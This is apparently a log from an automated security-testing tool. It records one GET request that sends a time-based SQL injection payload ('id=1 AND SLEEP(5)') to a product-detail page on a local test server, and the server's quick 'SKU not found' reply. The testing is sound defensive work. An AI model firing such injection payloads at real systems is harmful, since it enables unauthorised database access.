# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_product_detail_sqli_t
- **Call ID**: 3Eyj3LgFOcTZ4UsLWAWMo5wCdHa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1%20AND%20SLEEP%285%29
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (225 bytes):
GET /sku_product_detail.php?id=1%2520AND%2520SLEEP%25285%2529 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 215ns, connect: 306.399µs, server: 18.139155ms, total: 18.864326ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:225] saved to /home/djx/yakit-projects/temp/http-request-1333965315.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-3761898624.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:58:23 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
